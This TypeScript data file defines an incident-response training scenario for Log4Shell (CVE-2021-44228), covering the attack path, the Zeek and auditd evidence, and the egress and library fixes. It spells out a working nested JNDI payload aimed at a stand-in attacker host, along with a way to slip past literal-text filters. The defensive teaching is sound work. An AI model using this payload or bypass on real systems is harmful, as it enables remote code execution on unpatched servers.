import { LOG4SHELL_TELEMETRY } from './telemetry';
import type { AttackScenario } from '../types';
import type { RawScenarioStepGuideData } from '@/modules/scenarios/contracts';

export const scenario: AttackScenario = {
  id: 'log4shell-dfir',
  ownEventTexts: true,
  affectedHost: { name: 'APP-JVM-01', address: '10.20.40.22', os: 'Linux server with OpenJDK 8u181', kind: 'Target Server' },
  code: 'CVE-2021-44228',
  name: 'Log4Shell (CVE-2021-44228): A Logged Header Makes a Java Server Run Foreign Code',
  shortSubtitle: 'Log4j 2.14.1 on Java 8u181 · nested lookup, LDAP, class download, /bin/sh · Zeek and auditd evidence',
  category: 'NETWORK_WEB',
  severity: 'CRITICAL',
  primaryMitrePhase: 1,
  overview:
    'Log4j is a widely used Java library that writes log files. In the versions 2.0-beta9 to 2.14.1 it did more than write: it searched every message for expressions such as ${jndi:ldap://…} and evaluated them (CVE-2021-44228, CVSS 10.0). This scenario follows one request against a billing service. A plain text filter at the gateway stops the first attempt and misses the second, nested one. The server then asks the attacker for an object over LDAP, downloads a class file and starts /bin/sh. Zeek and auditd record these steps no matter how the header was disguised. At the end outbound traffic is denied by default, and a rebuilt server with Log4j 2.17.1 writes the same header down as plain text.',
  specs: [
    { term: 'VULNERABILITY', value: 'CVE-2021-44228 · CVSS 10.0 · in the CISA KEV catalog since 10 December 2021' },
    { term: 'AFFECTED', value: 'log4j-core 2.0-beta9 to 2.14.1, except 2.3.1 and later 2.3.x, 2.12.2 and later 2.12.x' },
    { term: 'CONDITION HERE', value: 'Java 8u181. From 8u191 on, Java refuses classes from a remote directory by default' },
    { term: 'NETWORK EVIDENCE', value: 'Zeek: LDAP to an external address, then the download of a .class file' },
    { term: 'HOST EVIDENCE', value: 'auditd: execve of /bin/sh with the parent process java, PID 4418' },
    { term: 'REPAIR', value: 'log4j-core 2.17.1 (Java 8), 2.12.4 (Java 7) or 2.3.2 (Java 6), and outbound traffic denied by default' },
  ],
  nodes: [
    {
      id: 'attacker',
      label: 'Attacker (198.51.100.42)',
      sublabel: 'Client, LDAP and HTTP server',
      role: 'attacker',
      x: 8,
      y: 30,
      details: {
        osOrType: 'One external host with three roles',
        pidOrPort: 'Client · LDAP port 1389 · HTTP port 8888',
        privilege: 'No account in the company',
        artifacts: [
          'Sends the header X-Api-Version with a lookup expression',
          'Answers the LDAP question with a class name and a web address',
          'Offers the file /Job.class for download',
        ],
        description:
          'Sends the request and then waits. All later connections are opened by the victim. The address belongs to a range that is reserved for documentation.',
      },
    },
    {
      id: 'edge_gw',
      label: 'EDGE-GW-02',
      sublabel: 'Nginx reverse proxy',
      role: 'server',
      x: 28,
      y: 30,
      details: {
        osOrType: 'Linux with Nginx, plain text filter for one header',
        pidOrPort: 'Port 443 in, port 8080 to APP-JVM-01',
        privilege: 'Reachable from the internet',
        artifacts: [
          'Access log with a custom format that includes X-Api-Version',
          'Refuses the exact text ${jndi: with status 403',
          'Forwards the nested form ${${lower:j}ndi: to APP-JVM-01',
        ],
        description:
          'Ends the encrypted connection, compares one header with one fixed text and forwards the request to the billing service.',
      },
    },
    {
      id: 'app_jvm',
      label: 'APP-JVM-01',
      sublabel: '10.20.40.22 · billing service',
      role: 'victim_host',
      x: 50,
      y: 30,
      details: {
        osOrType: 'Linux server with OpenJDK 8u181',
        pidOrPort: 'Port 8080',
        privilege: 'Application network 10.20.40.0/24',
        artifacts: [
          '/opt/billing/billing-api.jar contains log4j-core-2.14.1.jar',
          'Application log with the received version header',
          'auditd records every started program',
        ],
        description:
          'Internal server of the billing service. It writes the version header of a request to its log when it does not know the version.',
      },
    },
    {
      id: 'java_proc',
      label: 'java, PID 4418',
      sublabel: 'log4j-core 2.14.1 · Java 8u181',
      role: 'process',
      x: 70,
      y: 30,
      details: {
        osOrType: 'Process of the billing service',
        pidOrPort: 'PID 4418, later starts /bin/sh as PID 5102',
        privilege: 'Service account billing, UID 1001',
        artifacts: [
          'Table strLookupMap with the key jndi',
          'Address of the foreign class in the heap memory',
          'Child process /bin/sh, which a billing service never needs',
        ],
        description:
          'The process in which the header is evaluated, the foreign class is loaded and the shell is started.',
      },
    },
    {
      id: 'egress_fw',
      label: 'FW-EGRESS-01',
      sublabel: 'Outbound firewall',
      role: 'server',
      x: 88,
      y: 30,
      details: {
        osOrType: 'Linux firewall between the application network and the internet',
        pidOrPort: 'Rule set for outbound connections',
        privilege: 'First allows everything, from step 4 on denies by default',
        artifacts: [
          'Before the repair: outbound connections to any address are allowed',
          'After the repair: only listed targets are allowed',
          'Log prefix EGRESS-DENY for dropped connections',
        ],
        description:
          'The attack needs two outbound connections of the server. This firewall is the place where both can be stopped.',
      },
    },
    {
      id: 'sensors',
      label: 'Zeek and auditd',
      sublabel: 'Network sensor and host log',
      role: 'firewall_siem',
      x: 60,
      y: 72,
      details: {
        osOrType: 'Zeek at the outbound link, auditd on APP-JVM-01, both send to the SIEM',
        pidOrPort: 'conn.log, ldap_search.log, http.log, audit.log',
        privilege: 'Read only',
        artifacts: [
          'LDAP connection to port 1389, recognised by its content',
          'Download of /Job.class with the User-Agent Java/1.8.0_181',
          'execve of /bin/sh with ppid=4418',
        ],
        description:
          'Records what the server does, not what the header looks like. A disguised header therefore does not hide the attack here.',
      },
    },
  ],
  processTree: [
    {
      pid: 1,
      ppid: 0,
      name: 'systemd (APP-JVM-01)',
      commandLine: '/sbin/init',
      user: 'root (uid=0)',
      integrity: 'SYSTEM',
      status: 'normal',
      activeFromStage: 1,
      apiCalls: ['Starts the billing service, before the attack and again on the rebuilt server'],
    },
    {
      pid: 4418,
      ppid: 1,
      name: 'java (billing service, log4j-core 2.14.1)',
      commandLine: '/usr/lib/jvm/java-8-openjdk-amd64/bin/java -jar /opt/billing/billing-api.jar',
      user: 'billing (uid=1001)',
      integrity: 'Medium',
      status: 'injected',
      activeFromStage: 1,
      apiCalls: [
        'MessagePatternConverter.format() finds "${" in the message',
        'StrSubstitutor.replace() resolves ${lower:j} to the letter j',
        'JndiLookup.lookup() calls JndiManager.lookup() and opens the LDAP connection',
      ],
      memoryBlocks: [
        {
          address: '0x00000000C1A3F5D8',
          section: 'Java heap · key in strLookupMap of Interpolator',
          permissions: 'RW-',
          size: '4 KB',
          status: 'vulnerable',
          description:
            'Text of the key "jndi", two bytes per letter as Java 8 stores it. The table connects this key with an object of the class JndiLookup. This is the normal state of 2.14.1 and the reason why the attack works (why it is marked vulnerable: nobody changed it, the library is delivered like this).',
          hexPreview: '6A 00 6E 00 64 00 69 00 01 00 00 00 00 00 00 00  j.n.d.i.........',
        },
        {
          address: '0x00000000C2F07B40',
          section: 'Java heap · address of the foreign class',
          permissions: 'RW-',
          size: '4 KB',
          status: 'injected',
          description:
            'Beginning of the text http://198.51.100.42:8888/, which the LDAP answer delivered as javaCodeBase. It shows from which server the foreign class came, even when the network logs are gone (why it matters: only the attacker can have sent this address).',
          hexPreview: '68 00 74 00 74 00 70 00 3A 00 2F 00 2F 00 31 00  h.t.t.p.:././.1.',
        },
      ],
    },
    {
      pid: 5102,
      ppid: 4418,
      name: 'sh (started by java)',
      commandLine: '/bin/sh -c id',
      user: 'billing (uid=1001)',
      integrity: 'Medium',
      status: 'malicious',
      activeFromStage: 3,
      apiCalls: [
        'execve("/bin/sh"), syscall 59, recorded by auditd with ppid=4418',
        'The command id prints the account under which the attacker now works',
      ],
    },
    {
      pid: 6230,
      ppid: 1,
      name: 'java (rebuilt server, log4j-core 2.17.1)',
      commandLine: '/usr/lib/jvm/java-8-openjdk-amd64/bin/java -jar /opt/billing/billing-api.jar',
      user: 'billing (uid=1001)',
      integrity: 'Medium',
      status: 'normal',
      activeFromStage: 4,
      apiCalls: [
        'MessagePatternConverter.format() copies the message without evaluating it',
        'JndiManager.isJndiLookupEnabled() returns false, so the key jndi is not registered',
      ],
      memoryBlocks: [
        {
          address: '0x00000000C1B22E10',
          section: 'Java heap · key in strLookupMap of Interpolator',
          permissions: 'RW-',
          size: '4 KB',
          status: 'clean',
          description:
            'Text of the key "lower" in the same table of the new process. The other keys are still there, but a search for "jndi" finds no entry. An administrator would have to enable it with a system property.',
          hexPreview: '6C 00 6F 00 77 00 65 00 72 00 00 00 00 00 00 00  l.o.w.e.r.......',
        },
      ],
    },
  ],
  stages: [
    {
      index: 1,
      title: 'A Nested Header Passes the Text Filter',
      subtitle: 'The exact text is refused, the same text in another form is not',
      description:
        'The gateway refuses the plain text ${jndi:ldap:// with 403. The second request writes the letter j as ${lower:j}. The filter sees a different text and forwards the request to APP-JVM-01.',
      mitreTacticPhase: 1,
      mitreTechniqueId: 'T1190',
      mitreTechniqueName: 'Exploit Public-Facing Application',
      activeNodeIds: ['attacker', 'edge_gw', 'app_jvm', 'sensors'],
      compromisedNodeIds: ['attacker'],
      keySpecs: [
        { term: 'HEADER', value: 'X-Api-Version. Any field that the application logs would work' },
        { term: 'REQUEST 1', value: '${jndi:ldap://… answered with 403' },
        { term: 'REQUEST 2', value: '${${lower:j}ndi:ldap://… forwarded, the service answers with 200' },
      ],
    },
    {
      index: 2,
      title: 'Log4j Evaluates the Header and Calls the Attacker',
      subtitle: 'Text that should be written becomes an order',
      description:
        'The billing service logs the unknown version header. Log4j 2.14.1 finds "${" in the message, resolves the nested part and hands the address to JndiLookup, which opens an LDAP connection to 198.51.100.42, port 1389.',
      mitreTacticPhase: 1,
      mitreTechniqueId: 'T1190',
      mitreTechniqueName: 'Exploit Public-Facing Application',
      activeNodeIds: ['app_jvm', 'java_proc', 'attacker', 'egress_fw', 'sensors'],
      compromisedNodeIds: ['attacker', 'java_proc'],
      keySpecs: [
        { term: 'LIBRARY', value: 'log4j-core 2.14.1, message lookups are on by default' },
        { term: 'WAY THROUGH THE CODE', value: 'MessagePatternConverter, StrSubstitutor, Interpolator, JndiLookup' },
        { term: 'EVIDENCE', value: 'Zeek conn.log with service ldap_tcp to an external address' },
      ],
    },
    {
      index: 3,
      title: 'Java Downloads a Class and Starts a Shell',
      subtitle: 'Works directly only on Java before 8u191',
      description:
        'The LDAP answer names a class and the address http://198.51.100.42:8888/. Java 8u181 downloads /Job.class and runs it inside PID 4418. The class starts /bin/sh as PID 5102.',
      mitreTacticPhase: 2,
      mitreTechniqueId: 'T1059.004',
      mitreTechniqueName: 'Command and Scripting Interpreter: Unix Shell',
      activeNodeIds: ['attacker', 'java_proc', 'app_jvm', 'egress_fw', 'sensors'],
      compromisedNodeIds: ['attacker', 'app_jvm', 'java_proc'],
      keySpecs: [
        { term: 'DOWNLOAD', value: 'GET /Job.class, User-Agent Java/1.8.0_181' },
        { term: 'SHELL', value: '/bin/sh -c id, PID 5102, parent 4418, UID 1001' },
        { term: 'EVIDENCE', value: 'Zeek http.log and auditd records SYSCALL and EXECVE' },
      ],
    },
    {
      index: 4,
      title: 'Outbound Traffic Is Denied and the Server Rebuilt',
      subtitle: 'The same header arrives again and is only written down',
      description:
        'FW-EGRESS-01 denies new outbound connections that no rule allows. The memory of PID 4418 is saved as evidence. Then APP-JVM-01 is rebuilt from a clean image with log4j-core 2.17.1 and new passwords. In the new process, PID 6230, the header is plain text.',
      mitreTacticPhase: 1,
      mitreTechniqueId: 'T1190',
      mitreTechniqueName: 'Exploit Public-Facing Application',
      activeNodeIds: ['edge_gw', 'app_jvm', 'java_proc', 'egress_fw', 'sensors'],
      compromisedNodeIds: ['attacker'],
      keySpecs: [
        { term: 'FIREWALL', value: 'Deny by default. A list of ports is not enough, the attacker chooses the port' },
        { term: 'LIBRARY', value: 'log4j-core 2.17.1 for Java 8, 2.12.4 for Java 7, 2.3.2 for Java 6' },
        { term: 'PROOF', value: 'Version 2.17.1 is running, and the header causes no new EGRESS-DENY entry' },
      ],
    },
  ],
  telemetry: LOG4SHELL_TELEMETRY,
};

export const stepGuide: RawScenarioStepGuideData = {
  scenarioId: 'log4shell-dfir',
  briefing: {
    headline: 'Log4Shell (CVE-2021-44228): One Logged Header, Three Connections, One Shell',
    storyAnalogy:
      'A small company has a clerk with one duty: copy every note into the logbook. A stranger hands in a note with a red telephone sign. The clerk should copy the sign like any other text, but an old rule book says that this sign means “dial”. The clerk stops writing, lifts the red telephone and calls the stranger’s partner. After the call the clerk opens the back door from the inside, and an unknown device ends up in the server rack. The repair is a pulled outside line and a new rule book that knows only one order: copy.',
    plainSummary:
      'In this scenario (CVE-2021-44228, called Log4Shell) an attacker sends a web request with a special text in a header, then the logging library Log4j evaluates this text and asks the attacker’s server for an object, and Java downloads a program and starts a shell. Steps #1 to #3 follow this way through the gateway, the library and the operating system, with the log line that each step leaves behind (Nginx, Zeek and auditd). Step #4 shows the repair, a firewall that denies outbound traffic by default and a rebuilt server with Log4j 2.17.1. The memory section compares the old and the new process (PID 4418 and PID 6230) and shows which table entry makes the difference.',
    diagramTopologySummary:
      'Six nodes: the attacker (198.51.100.42), the gateway EDGE-GW-02, the server APP-JVM-01, its process java with PID 4418, the outbound firewall FW-EGRESS-01, and the sensors Zeek and auditd.',
    documentedAdvisory:
      'Based on the Log4j source code and security page of Apache, NVD, the CISA advisories AA21-356A and AA22-320A, and MITRE ATT&CK campaign C0017.',
  },
  steps: [
    {
      stepNumber: 1,
      mitreId: 'T1190',
      plainTitle: 'A Nested Header Passes the Text Filter',
      storyAnalogy:
        'A guard at the entrance has one picture of a forbidden sign. The first parcel shows exactly this sign, and the guard takes it off the belt. The second parcel shows the same sign cut into three pieces. It does not look like the picture, so the guard lets it through to the clerk in the office.',
      simpleExplanation:
        'Every web request contains headers (short named fields such as the browser type or the wanted version of a service). Many programs write some of them to a log file. The attacker puts a text into such a field that Log4j understands as an order. The gateway in front of the server looks for this text and refuses it. The second request writes one letter in a roundabout way (as a small order that means “the letter j in lower case”). A filter that compares fixed texts does not recognise this form.',
      howItWorksInPractice:
        'EDGE-GW-02 checks the header X-Api-Version for the text ${jndi: (the beginning of a lookup expression in Log4j). Request 1 contains it and is answered with 403. Request 2 contains ${${lower:j}ndi:ldap://198.51.100.42:1389/a} (an expression inside an expression). The gateway does not evaluate anything, so it finds no match and forwards the request to APP-JVM-01. The billing service there answers with 200, and the gateway passes this answer on. The public Suricata rule 2034647 has the same limit, because it also searches for the literal text. The project OWASP Core Rule Set had published rule 1005 in December 2021, which recognises nested expressions, but it was not enabled here. Newer versions of the rule set contain rule 944150 for the same purpose.',
      diagramAlignment:
        'Step #1: arrow 1 leads from the attacker to EDGE-GW-02. Only the second request goes on from there to APP-JVM-01.',
      detectionAndEvidence:
        'The Nginx access log shows both requests, one with 403 and one with 200. The 403 comes from the gateway itself, the 200 from the service behind it. Any status that comes from the service, also 404 or 500, means that the request got through. The default log format does not contain the header X-Api-Version. It must be added with a custom log_format, otherwise this evidence is missing. Nginx writes the line only when a request ends, so the line with 200 is younger than the connections that the request started.',
    },
    {
      stepNumber: 2,
      mitreId: 'T1190',
      plainTitle: 'Log4j Evaluates the Header and Calls the Attacker',
      storyAnalogy:
        'The clerk copies an ordinary note into the logbook and puts it into the tray. The next note carries the red telephone sign. In the middle of the line the clerk stops, lays the pen down, lifts the red telephone and dials. Outside, a stranger answers. The line in the logbook stays unfinished.',
      simpleExplanation:
        'A log library has a simple task: take a text and write it to a file. Log4j could do more. It replaced expressions in curly brackets by a value (for example by the current date). One of these expressions, jndi, asks a directory server for an object (a directory is a kind of address book in the network). The mistake was that Log4j searched for such expressions in the logged text itself. This text came from the attacker, so the attacker decided which server was asked.',
      howItWorksInPractice:
        'The class MessagePatternConverter (it writes the text of the message) finds "${" and passes the text on. StrSubstitutor first resolves the inner part and gets the letter j. The class Interpolator now sees the prefix jndi and looks it up in its table strLookupMap (a list that connects each prefix with a helper object). The helper is JndiLookup, and it opens an LDAP connection to 198.51.100.42 on port 1389. All versions from 2.0-beta9 to 2.14.1 behave like this without any special setting, except the repair releases for older Java versions (2.3.1 and later 2.3.x, 2.12.2 and later 2.12.x). The switch formatMsgNoLookups exists only since 2.10, and Apache calls it an insufficient protection.',
      diagramAlignment:
        'Step #2: arrow 2 leads from the process java on APP-JVM-01 to the attacker. The direction matters: the victim opens this connection.',
      detectionAndEvidence:
        'Zeek (version 6.2 or later, which is newer than this story) writes an entry to ldap_search.log with base_object a as soon as the search is answered. After the connection has ended, it adds an entry to conn.log with service ldap_tcp, source 10.20.40.22 and an external target. An application server normally never speaks LDAP with an address on the internet.',
    },
    {
      stepNumber: 3,
      mitreId: 'T1059.004',
      plainTitle: 'Java Downloads a Class and Starts a Shell',
      storyAnalogy:
        'The call told the clerk what to do next. A stranger lifts a red box out of a van behind the house. The clerk slides the back door open from the inside, takes an unknown device out of the box and puts it into the server rack. One lamp after another turns red, and the camera in the corner has recorded everything.',
      simpleExplanation:
        'The directory answer does not contain the object itself. It contains the name of a program part (in Java called a class) and the web address where it lies. Old Java versions follow this address, download the file and run it. The downloaded code now works inside the billing service and has the same rights. It starts a shell (a program that accepts commands), and the attacker has reached the goal: commands on a foreign server.',
      howItWorksInPractice:
        'The answer names the class Job and http://198.51.100.42:8888/ in the attribute javaCodeBase (the place from which Java may load the class). Java 8u181 sends GET /Job.class, loads the file into PID 4418 and runs it. The class calls /bin/sh -c id (a harmless test that prints the current account). From Java 8u191 on this direct way is closed by default. That is no complete protection, because attackers can use classes that are already installed on the server. An update of Log4j is therefore necessary on every Java version.',
      diagramAlignment:
        'Step #3: arrow 3 leads from java to the sensors, because auditd records the start of the shell. The download before it runs between java and the attacker, on the same way as arrow 2.',
      detectionAndEvidence:
        'Zeek http.log shows the download of a .class file with the User-Agent Java/1.8.0_181. The auditd record SYSCALL shows syscall=59, ppid=4418 and comm="sh". The record contains only the parent number, so the name java must be added from the process list.',
    },
    {
      stepNumber: 4,
      mitreId: 'T1190',
      plainTitle: 'Outbound Traffic Is Denied and the Server Rebuilt',
      storyAnalogy:
        'An engineer pulls the plug of the outside line and closes the cabinet. Then the red rule book goes into a crate, and a green one takes its place. The same red note lies on the desk again. This time the clerk copies it line by line, nobody touches the telephone, and the stranger outside walks away.',
      simpleExplanation:
        'Two measures work together. The firewall stops new connections from the server to unknown addresses (it allows only what is on a list). That takes effect at once, even while the old library is still running. Connections that are already open must be cut as well, because the foreign code may have opened one before. The second measure removes the cause: a new version of Log4j that no longer evaluates the logged text. Because foreign code already ran on this server, an update alone is not enough here. The server is built anew, and all passwords and keys that it knew are changed.',
      howItWorksInPractice:
        'FW-EGRESS-01 gets a rule that denies outbound connections by default (blocking only the well-known LDAP ports would not help, because the attacker chooses the port). Next, the memory of PID 4418 is saved, because the rebuild destroys it. Then APP-JVM-01 is rebuilt with log4j-core 2.17.1. The change came in several releases: 2.15.0 turned message lookups off, 2.16.0 removed them and disabled JNDI by default, 2.17.0 removed LDAP from JNDI, and 2.17.1 fixed one more flaw in the JDBC appender (CVE-2021-44832, a different attack way). CISA names 2.17.1 for Java 8, 2.12.4 for Java 7 and 2.3.2 for Java 6. For a new project, take a current release.',
      diagramAlignment:
        'Step #4: arrow 4 leads from java to FW-EGRESS-01 and ends there. It does not reach the attacker.',
      detectionAndEvidence:
        'The firewall log shows the entry EGRESS-DENY for the last attempt of the old process. The new process writes the same header as plain text and causes no further EGRESS-DENY entry. The text alone proves nothing: the old version also writes it unchanged when the lookup fails, for example because the firewall blocks it. So two things must be checked: the version that is running and the firewall log. Zeek conn.log then shows no connection from 10.20.40.22 to an unknown address either.',
    },
  ],
};
